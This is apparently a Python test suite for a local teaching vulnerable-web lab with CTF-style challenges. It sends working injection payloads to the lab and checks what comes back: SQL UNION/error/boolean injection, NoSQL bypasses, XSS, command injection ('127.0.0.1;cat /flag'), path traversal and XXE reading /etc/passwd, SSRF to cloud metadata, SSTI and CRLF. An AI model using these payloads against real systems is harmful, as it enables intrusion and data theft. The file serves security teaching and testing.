#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""test_r30_lab_story_stages.py — 第 30 轮（v1.1.0）：靶场全量有趣文案 + 旧 14 关两阶段 Boss 彩蛋测试。

覆盖：
  * 44 关元数据每关都有 story（有趣小剧场）和 hint（直白提示），旧 14 关 stages==2 且带 stage2_hint；
    首页是故事化新手村地图（区块旁白 + 每关 story，HTML 正确转义不出现裸 <script>，不泄露 flag）；
  * SQL 家族（get/err/bool/post/json）阶段 2 经同一注入点读取 secrets 表 name='stage2' Boss 宝箱；
  * 其余 8 个老靶位（nosql/xss/cmd/path/ssrf/ssti/crlf/xxe）阶段 2 触发条件 + 负面不泄露检查；
  * 所有页面/响应都有有趣文案且保留机器可读标记（<table> / XPATH / OK/FAIL 互斥 / (slept) / XML <mood> 等）；
  * --list CLI 输出剧情/提示/两阶段标记；lab_patrol 默认 9 端点仍全绿。
"""
import html
import http.client
import json
import os
import socket
import subprocess
import sys
import time
import urllib.parse
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
LAB = os.path.join(ROOT, "scripts", "web", "lab", "vuln_lab.py")
AUTO = os.path.join(ROOT, "scripts", "automation")


def free_port():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


PORT = free_port()
BASE = "http://127.0.0.1:%d" % PORT
proc = subprocess.Popen([sys.executable, LAB, "--port", str(PORT)], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                        text=True, encoding="utf-8", errors="replace")
_t0 = time.time()
while time.time() - _t0 < 15:
    try:
        with urllib.request.urlopen(BASE + "/", timeout=1) as r:
            r.read()
        break
    except Exception:
        time.sleep(0.2)
else:
    proc.kill()
    raise RuntimeError("vuln_lab 启动超时")


def fetch(path, headers=None, data=None, method=None):
    req = urllib.request.Request(BASE + path, headers=headers or {}, data=data, method=method)
    with urllib.request.urlopen(req, timeout=5) as r:
        return r.status, dict(r.headers.items()), r.read().decode("utf-8", "replace")


def post(path, body, headers=None, ctype="application/x-www-form-urlencoded"):
    hd = {"Content-Type": ctype}
    hd.update(headers or {})
    return fetch(path, headers=hd, data=body.encode("utf-8"), method="POST")


def raw_get(path):
    c = http.client.HTTPConnection("127.0.0.1", PORT, timeout=5)
    c.request("GET", path)
    r = c.getresponse()
    body = r.read().decode("utf-8", "replace")
    hdrs = dict(r.getheaders())
    st = r.status
    c.close()
    return st, hdrs, body


# ── 元数据 / 故事化首页 ─────────────────────────────────────────────────────
def test_story_metadata_and_storybook_homepage():
    st, _, body = fetch("/")
    assert st == 200
    # 故事化导览
    assert "<blockquote>" in body and "酒馆区" in body and "城墙根" in body and "信息泄露巷" in body, body[:300]
    assert "译码铺" in body and "身份迷宫" in body
    # 安全转义：xss 剧情里有 <script> 字样，首页必须是转义后的 &lt;script&gt;，不能是裸标签
    assert "<script>" not in body and "&lt;script&gt;" in body
    assert "flag{" not in body
    j = json.loads(fetch("/challenges")[2])
    assert j["count"] == 44 and len(j["challenges"]) == 44
    assert j["version"] == "1.1"
    staged = []
    for c in j["challenges"]:
        assert len(c["story"]) >= 12 and len(c["hint"]) >= 8, c
        assert c["story"] != c["hint"], c
        assert len(c["title"]) >= 4, c
        # 每关 story 都出现在首页（转义后）
        assert html.escape(c["story"]) in body, c["id"]
        if c["stages"] == 2:
            staged.append(c["id"])
            assert c.get("stage2_hint"), c
        else:
            assert "stage2_hint" not in c
    assert len(staged) == 14 and "sqli_union" in staged and "xxe" in staged and "nosql" in staged, staged
    assert "flag{" not in json.dumps(j, ensure_ascii=False)


# ── SQL 家族阶段 2：secrets.name='stage2' Boss 宝箱 ─────────────────────────
def test_sql_family_stage2_boss_box():
    BOSS = "flag{s2_sql_boss_box}"
    # 负面：阶段 1 页面不泄露 Boss flag
    for path in ("/vuln/get?id=1", "/vuln/err?id=1", "/vuln/bool?id=1", "/vuln/time?id=1"):
        assert BOSS not in fetch(path)[2], path
    # get: UNION
    u = fetch("/vuln/get?id=" + urllib.parse.quote("1 union select 1,2,(select value from secrets where name='stage2') --"))[2]
    assert BOSS in u, u[:400]
    # err: extractvalue
    e = fetch("/vuln/err?id=" + urllib.parse.quote("1 and extractvalue(1,concat(0x7e,(select value from secrets where name='stage2')))"))[2]
    assert "XPATH syntax error" in e and BOSS in e, e[:400]
    # bool: 条件真假 -> OK / FAIL
    t = fetch("/vuln/bool?id=" + urllib.parse.quote("1 and substr((select value from secrets where name='stage2'),1,4)='flag'"))[2]
    f = fetch("/vuln/bool?id=" + urllib.parse.quote("1 and substr((select value from secrets where name='stage2'),1,4)='xxxx'"))[2]
    assert "OK" in t and "FAIL" not in t, t
    assert "FAIL" in f and "OK" not in f, f
    # post 表单
    st, _, b = post("/vuln/post", "id=" + urllib.parse.quote("1 union select 1,2,(select value from secrets where name='stage2') --"))
    assert st == 200 and BOSS in b, b[:300]
    # json 注入
    payload = json.dumps({"username": "' union select (select value from secrets where name='stage2') -- "})
    st, _, b = post("/vuln/json", payload, ctype="application/json")
    assert st == 200 and BOSS in json.loads(b).get("row", ""), b


# ── 其余 8 个老靶位阶段 2 + 负面不泄露 ──────────────────────────────────────
def test_stage2_other_targets_and_negatives():
    # nosql
    j1 = json.loads(fetch("/vuln/nosql?user=" + urllib.parse.quote("[$ne]=1"))[2])
    assert j1["login"] is True and "drawer" not in j1, j1
    j2 = json.loads(fetch("/vuln/nosql?user=" + urllib.parse.quote("[$regex]=^admin"))[2])
    assert j2.get("drawer") == "flag{s2_nosql_regex_drawer}", j2
    # xss
    assert "flag{s2_xss_cookie_heist}" not in fetch("/vuln/xss?q=hi")[2]
    assert "flag{s2_xss_cookie_heist}" in fetch("/vuln/xss?q=" + urllib.parse.quote("<script>document.cookie</script>"))[2]
    # cmd
    c1 = fetch("/vuln/cmd?host=" + urllib.parse.quote("127.0.0.1;id"))[2]
    assert "uid=33" in c1 and "flag{s2_cmd_cat_flag}" not in c1
    c2 = fetch("/vuln/cmd?host=" + urllib.parse.quote("127.0.0.1;cat /flag"))[2]
    assert "flag{s2_cmd_cat_flag}" in c2, c2
    # path
    p1 = fetch("/vuln/path?file=" + urllib.parse.quote("../../etc/passwd"))[2]
    assert "root:x:0:0" in p1 and "flag{s2_path_root_flag}" not in p1
    p2 = fetch("/vuln/path?file=" + urllib.parse.quote("../../flag"))[2]
    assert "flag{s2_path_root_flag}" in p2, p2
    assert "flag{s2_path_root_flag}" not in fetch("/vuln/path?file=" + urllib.parse.quote("flag.txt"))[2]
    # ssrf
    s1 = fetch("/vuln/ssrf?url=" + urllib.parse.quote("http://169.254.169.254/latest/meta-data/"))[2]
    assert "ami-id" in s1 and "flag{s2_ssrf_iam_creds}" not in s1
    s2 = fetch("/vuln/ssrf?url=" + urllib.parse.quote("http://169.254.169.254/latest/user-data"))[2]
    assert "flag{s2_ssrf_iam_creds}" in s2, s2
    # ssti
    t1 = fetch("/vuln/ssti?name=" + urllib.parse.quote("{{7*7}}"))[2]
    assert "49" in t1 and "flag{s2_ssti_global_flag}" not in t1
    t2 = fetch("/vuln/ssti?name=" + urllib.parse.quote("{{flag}}"))[2]
    assert "flag{s2_ssti_global_flag}" in t2, t2
    # crlf：普通注入只有 X-Injected；带 X-Boss 才额外给 X-Stage2
    st, hd, _ = raw_get("/vuln/crlf?next=" + urllib.parse.quote("/%0d%0aX-Injected: W7XK"))
    assert st == 302 and hd.get("X-Injected") == "W7XK" and "X-Stage2" not in hd, hd
    st, hd, _ = raw_get("/vuln/crlf?next=" + urllib.parse.quote("/%0d%0aX-Boss: 1"))
    assert st == 302 and hd.get("X-Injected") == "W7XK" and hd.get("X-Stage2") == "flag{s2_crlf_boss_header}", hd
    # xxe
    x1 = post("/vuln/xxe", '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
              ctype="application/xml")[2]
    assert "root:x:0:0" in x1 and "flag{s2_xxe_root_flag}" not in x1 and "<mood>" in x1
    x2 = post("/vuln/xxe", '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///flag">]><r>&x;</r>',
              ctype="application/xml")[2]
    assert "flag{s2_xxe_root_flag}" in x2, x2
    # json NoSQL 绕过兼容
    jn = json.loads(post("/vuln/json", json.dumps({"username": "$ne"}), ctype="application/json")[2])
    assert jn.get("login") is True and "nosql" in jn.get("msg", ""), jn


# ── 全量有趣文案 + 机器可读标记兼容 ─────────────────────────────────────────
def test_fun_copy_and_machine_markers():
    # 旧 GET 页面：每页有 NPC 吐槽 + 机器标记
    checks = [
        ("/vuln/get?id=1", ["酒馆老板", "<h1>user</h1>", "<table border=1>"]),
        ("/vuln/err?id=1", ["店小二", "<p>ok</p>"]),
        ("/vuln/bool?id=1", ["布尔村保安", "OK"]),
        ("/vuln/time?id=1", ["时间村保安", "OK"]),
        ("/vuln/xss?q=hi", ["公告牌", "<div id=out>"]),
        ("/vuln/cmd?host=127.0.0.1", ["网管", "<pre>"]),
        ("/vuln/path?file=readme.txt", ["门卫大爷", "readme:"]),
        ("/vuln/ssrf?url=http://example.com/", ["服务器摊手"]),
        ("/vuln/ssti?name=guest", ["模板魔法师", "Hello guest"]),
        ("/vuln/crlf?next=/", ["跳转员", "continue"]),
    ]
    for path, kws in checks:
        body = fetch(path)[2]
        for kw in kws:
            assert kw in body, (path, kw, body[:200])
    # OK / FAIL 互斥（注释不引入另一边的关键字，保证盲注判据不串）
    ok_b = fetch("/vuln/bool?id=1")[2]
    fail_b = fetch("/vuln/bool?id=" + urllib.parse.quote("1 and 1=2"))[2]
    assert "OK" in ok_b and "FAIL" not in ok_b, ok_b
    assert "FAIL" in fail_b and "OK" not in fail_b, fail_b
    ok_t = fetch("/vuln/time?id=1")[2]
    fail_t = fetch("/vuln/time?id=" + urllib.parse.quote("1 and 1=2"))[2]
    assert "OK" in ok_t and "FAIL" not in ok_t
    assert "FAIL" in fail_t and "OK" not in fail_t
    # 不带参数 JSON 成功也有后厨吐槽 / nosql 有保安文案
    assert "保安" in fetch("/vuln/nosql?user=admin&pass=x")[2]
    assert "后厨" in post("/vuln/post", "id=1")[2]
    assert "解析器" in post("/vuln/xxe", "<r>hello</r>", ctype="application/xml")[2]
    # easy 页面都套了「有趣标题 + 小剧场」壳（抽查 10 个关键词）
    for path, kw in [
        ("/easy/hidden-admin", "村长"), ("/easy/headers", "铅笔"), ("/easy/comment", "设计师"),
        ("/easy/base64", "乱码君"), ("/easy/rot13", "座位"), ("/easy/md5", "排行榜"),
        ("/easy/idor?uid=1", "打工人"), ("/easy/waf?q=hi", "小本本"), ("/easy/js", "搬运工"),
        ("/easy/ua", "牌子"), ("/easy/params", "服务器"), ("/easy/redirect", "302"),
    ]:
        st, hd, body = fetch(path)
        assert kw in body, (path, kw, body[:200])
    # 每个 easy/metadata 提示仍是直白大白话（元数据 hint 含"试试/看/加/访问/跟随/猜"等动作词之一）
    j = json.loads(fetch("/challenges")[2])
    for c in j["challenges"]:
        if c["id"] in ("sqli_union", "sqli_err"):
            continue  # 这两个是进阶 SQL，hint 用 UNION/extractvalue 术语
        assert any(w in c["hint"] for w in ("试试", "看", "加", "访问", "试", "猜", "用", "传", "换", "读", "跟",
                                            "GET", "POST", "把", "改", "先", "带", "找", "查", "解", "拿", "想", "?")) , c
        assert "flag{" not in c["hint"] and "flag{" not in c["story"], c


def test_list_cli_and_patrol():
    p = subprocess.run([sys.executable, LAB, "--list"], capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=30)
    assert p.returncode == 0
    out = p.stdout
    assert "剧情：" in out and "提示：" in out and "共 44 关" in out and "两阶段" in out
    assert out.count("[两阶段]") == 14, out.count("[两阶段]")
    assert "flag{" not in out, "--list 关卡表不应泄露答案"
    # lab_patrol 默认 9 端点在新版本上仍全绿
    pr = subprocess.run([sys.executable, os.path.join(AUTO, "lab_patrol.py"), "--base", BASE, "--timeout", "4", "--json"],
                        capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=60, cwd=ROOT)
    assert pr.returncode == 0, pr.stderr[-300:]
    jp = json.loads(pr.stdout)
    assert jp["ok"] is True and jp["total"] == 9 and jp["ok_count"] == 9, jp


# ── QA 工程师视角纠错回归（普通网安大一新生视角审查发现的问题） ────────────────
def test_qa_findings_regressions():
    # QA-1：nosql admin + 任意密码不再登录成功（之前只要密码非空就 login=true，不符合直觉）
    j_wrong = json.loads(fetch("/vuln/nosql?user=admin&pass=wrong")[2])
    assert j_wrong["login"] is False, j_wrong
    j_good = json.loads(fetch("/vuln/nosql?user=admin&pass=admin123")[2])
    assert j_good["login"] is True and "drawer" not in j_good, j_good
    # QA-2：/easy/api/user 默认也是「有趣 + 不泄露」：有 mood、无 flag/debug 字段；?debug=1 有 flag/debug/mood
    j0 = json.loads(fetch("/easy/api/user")[2])
    assert j0["user"] == "guest" and "flag" not in j0 and "debug" not in j0 and j0.get("mood"), j0
    j1 = json.loads(fetch("/easy/api/user?debug=1")[2])
    assert j1["debug"] is True and j1["flag"] == "flag{api_json_debug}" and "调试" in j1.get("mood", ""), j1
    # QA-3：/vuln/json 成功响应带有趣 mood 且旧字段 login/rows 兼容
    jr = json.loads(post("/vuln/json", json.dumps({"username": "admin"}), ctype="application/json")[2])
    assert jr.get("login") is True and jr.get("rows") == 1 and "后厨" in jr.get("mood", ""), jr
    # QA-4：首页/关卡表/--list 不泄露任何 flag 答案（含 Boss 彩蛋）
    src = open(LAB, encoding="utf-8").read()
    import re as _re
    all_flags = set(_re.findall(r"flag\{[a-z0-9_]+\}", src))
    assert all_flags, "源码应有 flag 字面量"
    meta_txt = fetch("/")[2] + fetch("/challenges")[2]
    for f in all_flags:
        assert f not in meta_txt, ("关卡表泄露 flag", f)


def main():
    tests = [(k, v) for k, v in sorted(globals().items()) if k.startswith("test_") and callable(v)]
    passed, failed = 0, []
    for name, fn in tests:
        try:
            fn(); passed += 1; print("PASS  %s" % name)
        except Exception as e:
            failed.append((name, e)); print("FAIL  %s\n      %s: %s" % (name, type(e).__name__, e))
    print("\n%d passed, %d failed / %d total" % (passed, len(failed), len(tests)))
    return 1 if failed else 0


if __name__ == "__main__":
    try:
        code = main()
    finally:
        try:
            proc.terminate()
            proc.wait(timeout=3)
        except Exception:
            proc.kill()
    sys.exit(code)